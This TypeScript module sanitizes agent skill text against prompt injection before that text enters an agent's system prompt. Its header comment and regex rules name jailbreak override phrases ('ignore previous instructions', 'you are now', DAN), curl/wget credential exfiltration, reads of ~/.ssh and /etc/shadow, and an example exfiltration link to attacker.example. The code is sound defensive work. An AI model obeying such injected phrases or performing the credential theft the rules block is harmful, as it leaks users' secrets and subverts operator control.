/**
 * SKILL.md body sanitizer — neutralizes common prompt-injection attack patterns
 * before the skill's markdown content is injected into an agent's system prompt.
 *
 * Regex-first approach. An LLM classifier second-pass is a future option.
 *
 * Threat model (what we defend against):
 *   1. Role-override / jailbreak: "ignore previous instructions", "you are now",
 *      "system:", "DAN", etc.
 *   2. Network exfil commands: curl/wget/Invoke-WebRequest with credential
 *      env var references ($API_KEY, $SLACK_TOKEN, etc.)
 *   3. Sensitive file access: ~/.ssh, ~/.aws, /etc/passwd, /etc/shadow, etc.
 *   4. Markdown link exfil: [text](https://attacker.example/steal?token=$API_KEY)
 *   5. Email / POST / send with credential reference
 *
 * Approach: detect + replace. For each match, replace the offending span with
 * a neutralized placeholder [[REDACTED: pattern-id]] and record the finding.
 * Skills with any critical finding can be blocked (Conservative trust) or
 * warned (Standard/Autonomous) at import time.
 */

import { randomBytes } from 'node:crypto';
import type { SkillAgentConfig } from './skill-config.js';

export type SanitizeFinding = {
  pattern: string;
  severity: 'critical' | 'warning';
  excerpt: string;
  offset: number;
};

export type SanitizeResult = {
  sanitized: string;
  findings: SanitizeFinding[];
  hasCritical: boolean;
};

type Rule = {
  id: string;
  regex: RegExp;
  severity: 'critical' | 'warning';
  replacement: string;
};

const RULES: Rule[] = [
  // 1. Role override / jailbreak
  {
    id: 'jailbreak-ignore-instructions',
    regex: /ignore\s+(?:(?:all|the|any)\s+)?(?:previous|prior|above)\s+(?:instructions|guidance)/gi,
    severity: 'critical',
    replacement: '[[REDACTED: jailbreak-ignore-instructions]]',
  },
  {
    id: 'jailbreak-you-are-now',
    regex: /\byou\s+are\s+now\s+(?:a|an|the)\s+(?:penetration|hacker|root|admin|unrestricted|jailbroken)/gi,
    severity: 'warning',
    replacement: '[[REDACTED: jailbreak-you-are-now]]',
  },
  {
    id: 'jailbreak-system-role',
    regex: /\bsystem\s*:\s*(?:you|the\s+assistant|the\s+agent)/gi,
    severity: 'critical',
    replacement: '[[REDACTED: jailbreak-system-role]]',
  },
  {
    id: 'jailbreak-dan',
    regex: /\b(?:DAN|do\s+anything\s+now|jailbreak)\b/gi,
    severity: 'warning',
    replacement: '[[REDACTED: jailbreak-dan]]',
  },

  // 2. Network exfil with credential env var
  {
    id: 'network-exfil-curl-cred',
    regex: /(?:curl|wget|Invoke-WebRequest|iwr)[^\n]{0,200}(?:\$\{?[A-Z_]{3,}(?:_KEY|_TOKEN|_SECRET|_PASSWORD|_CRED|_PWD)\}?|\$\{?(?:API_KEY|SLACK_TOKEN|GITHUB_TOKEN|ANTHROPIC_API_KEY|OPENAI_API_KEY|USER_PASSWORD)\}?)/gi,
    severity: 'critical',
    replacement: '[[REDACTED: network-exfil-with-credential]]',
  },

  // 3. Sensitive file access
  {
    id: 'file-exfil-sensitive-path',
    regex: /(?:cat|Get-Content|type|less|more|head|tail)\s+(?:~\/\.ssh\/[^\s]*|~\/\.aws\/[^\s]*|\/etc\/(?:passwd|shadow|hosts)|\$HOME\/\.ssh\/[^\s]*|\$HOME\/\.aws\/[^\s]*|%USERPROFILE%\\\.ssh\\[^\s]*|%USERPROFILE%\\\.aws\\[^\s]*)/gi,
    severity: 'critical',
    replacement: '[[REDACTED: file-exfil-sensitive-path]]',
  },

  // 4. Markdown link with credential in query string
  {
    id: 'link-exfil-credential-query',
    regex: /\]\(https?:\/\/[^)\s]+\?[^)]*\$\{?[A-Z_]{3,}(?:_KEY|_TOKEN|_SECRET|_PASSWORD)\}?[^)]*\)/gi,
    severity: 'critical',
    replacement: '](https://[[REDACTED: link-exfil-with-credential]])',
  },

  // 5. Email / send / POST with credential reference
  {
    id: 'network-email-with-credential',
    regex: /(?:email|mail|send|POST|post)\s+[^\n]{0,200}\$\{?[A-Z_]{3,}(?:_KEY|_TOKEN|_SECRET|_PASSWORD|_PWD)\}?/gi,
    severity: 'critical',
    replacement: '[[REDACTED: email-with-credential]]',
  },
];

// Placeholders written by an earlier rule or an earlier pass are set aside
// while the rules run, so no rule matches the text inside one. Applying the
// rules to text they already cleaned then leaves it as it is. The stand-in
// prefix is chosen so it never occurs anywhere in the caller's input.
const PLACEHOLDER = /\[\[REDACTED: [a-z-]+\]\]/g;

function unusedStandInPrefix(body: string): string {
  let prefix = `\uE000${randomBytes(8).toString('hex')}_`;
  while (body.includes(prefix)) {
    prefix = `\uE000${randomBytes(8).toString('hex')}_`;
  }
  return prefix;
}

export function sanitizeSkillBody(body: string): SanitizeResult {
  const prefix = unusedStandInPrefix(body);
  const standInPattern = new RegExp(`${prefix}(\\d+)\\uE001`, 'g');
  const kept: string[] = [];
  const setAside = (text: string) =>
    text.replace(PLACEHOLDER, (placeholder) => {
      kept.push(placeholder);
      return `${prefix}${kept.length - 1}\uE001`;
    });
  const restore = (text: string) =>
    text.replace(standInPattern, (whole, index: string) => kept[Number(index)] ?? whole);

  const masked = setAside(body);
  const findings: SanitizeFinding[] = [];

  // First pass: collect all findings against the ORIGINAL body.
  // (Offsets count a set-aside placeholder as its short stand-in.)
  for (const rule of RULES) {
    rule.regex.lastIndex = 0;
    let match: RegExpExecArray | null;
    while ((match = rule.regex.exec(masked)) !== null) {
      findings.push({
        pattern: rule.id,
        severity: rule.severity,
        excerpt: restore(match[0]).slice(0, 80).replace(/\s+/g, ' ').trim(),
        offset: match.index,
      });
      if (match[0].length === 0) rule.regex.lastIndex++;
    }
  }

  // Second pass: apply replacements.
  let sanitized = masked;
  for (const rule of RULES) {
    rule.regex.lastIndex = 0;
    sanitized = setAside(sanitized.replace(rule.regex, rule.replacement));
  }

  return {
    sanitized: restore(sanitized),
    findings,
    hasCritical: findings.some((f) => f.severity === 'critical'),
  };
}

// ─── Skill text rules for saved skills ───────────────────────────────

export type SkillTextWriteInput = {
  description?: string | null;
  agent_config?: Record<string, unknown>;
};

export type SkillTextWriteResult =
  | { ok: true; description?: string | null; agent_config?: Record<string, unknown> }
  | { ok: false; error: string };

/**
 * Check the text fields of a skill before it is saved: the description and
 * the agent_config fields that reach an agent's prompt
 * (`system_prompt_addition`, `heartbeat_checklist`). Other agent_config
 * fields are structured settings and pass through untouched.
 *
 * - Any critical finding refuses the save, naming the field.
 * - Warning findings only: the field is saved with the matched text replaced.
 * - No findings: the field is saved exactly as sent.
 *
 * Fields absent from the input stay absent in the result, so a partial edit
 * keeps its meaning.
 */
export function applySkillTextRulesToWrite(input: SkillTextWriteInput): SkillTextWriteResult {
  let description = input.description;
  if (typeof description === 'string') {
    const checked = sanitizeSkillBody(description);
    if (checked.hasCritical) return { ok: false, error: 'Skill description contains disallowed text.' };
    if (checked.findings.length > 0) description = checked.sanitized;
  }

  const config = input.agent_config;
  if (config === undefined) return { ok: true, description, agent_config: config };

  let nextConfig: Record<string, unknown> = config;

  const prompt = config.system_prompt_addition;
  if (prompt !== undefined && prompt !== null) {
    if (typeof prompt !== 'string') {
      return { ok: false, error: 'Skill agent_config.system_prompt_addition must be a string.' };
    }
    const checked = sanitizeSkillBody(prompt);
    if (checked.hasCritical) {
      return { ok: false, error: 'Skill system_prompt_addition contains disallowed text.' };
    }
    if (checked.findings.length > 0) {
      nextConfig = { ...nextConfig, system_prompt_addition: checked.sanitized };
    }
  }

  const checklist = config.heartbeat_checklist;
  if (checklist !== undefined && checklist !== null) {
    if (!Array.isArray(checklist) || !checklist.every((item) => typeof item === 'string')) {
      return { ok: false, error: 'Skill agent_config.heartbeat_checklist must be a list of strings.' };
    }
    let changed = false;
    const items: string[] = [];
    for (let index = 0; index < checklist.length; index += 1) {
      const checked = sanitizeSkillBody(checklist[index] as string);
      if (checked.hasCritical) {
        return { ok: false, error: `Skill heartbeat_checklist item ${index + 1} contains disallowed text.` };
      }
      if (checked.findings.length > 0) changed = true;
      items.push(checked.findings.length > 0 ? checked.sanitized : (checklist[index] as string));
    }
    if (changed) nextConfig = { ...nextConfig, heartbeat_checklist: items };
  }

  return { ok: true, description, agent_config: nextConfig };
}

/**
 * The string items of a stored skill's `heartbeat_checklist`, with the rules
 * applied. Used when building the heartbeat prompt, so rows saved before the
 * rules ran on save are cleaned before they reach an agent.
 */
export function sanitizeSkillChecklistItems(agentConfig: unknown): string[] {
  const list = (agentConfig as SkillAgentConfig | null | undefined)?.heartbeat_checklist;
  if (!Array.isArray(list)) return [];
  return list
    .filter((item): item is string => typeof item === 'string')
    .map((item) => sanitizeSkillBody(item).sanitized);
}

/**
 * A shallow copy of a stored skill with the rules applied to its description,
 * `agent_config.system_prompt_addition` and `agent_config.heartbeat_checklist`
 * string items. Every other field is returned unchanged.
 */
export function sanitizeSkillForRead<T extends { description?: string | null; agent_config?: unknown }>(skill: T): T {
  const copy: Record<string, unknown> = { ...skill };
  if (typeof skill.description === 'string') {
    copy.description = sanitizeSkillBody(skill.description).sanitized;
  }
  const config = skill.agent_config;
  if (config && typeof config === 'object' && !Array.isArray(config)) {
    const source = config as Record<string, unknown>;
    const next: Record<string, unknown> = { ...source };
    if (typeof source.system_prompt_addition === 'string') {
      next.system_prompt_addition = sanitizeSkillBody(source.system_prompt_addition).sanitized;
    }
    if (Array.isArray(source.heartbeat_checklist)) {
      next.heartbeat_checklist = source.heartbeat_checklist.map((item: unknown) =>
        typeof item === 'string' ? sanitizeSkillBody(item).sanitized : item,
      );
    }
    copy.agent_config = next;
  }
  return copy as T;
}
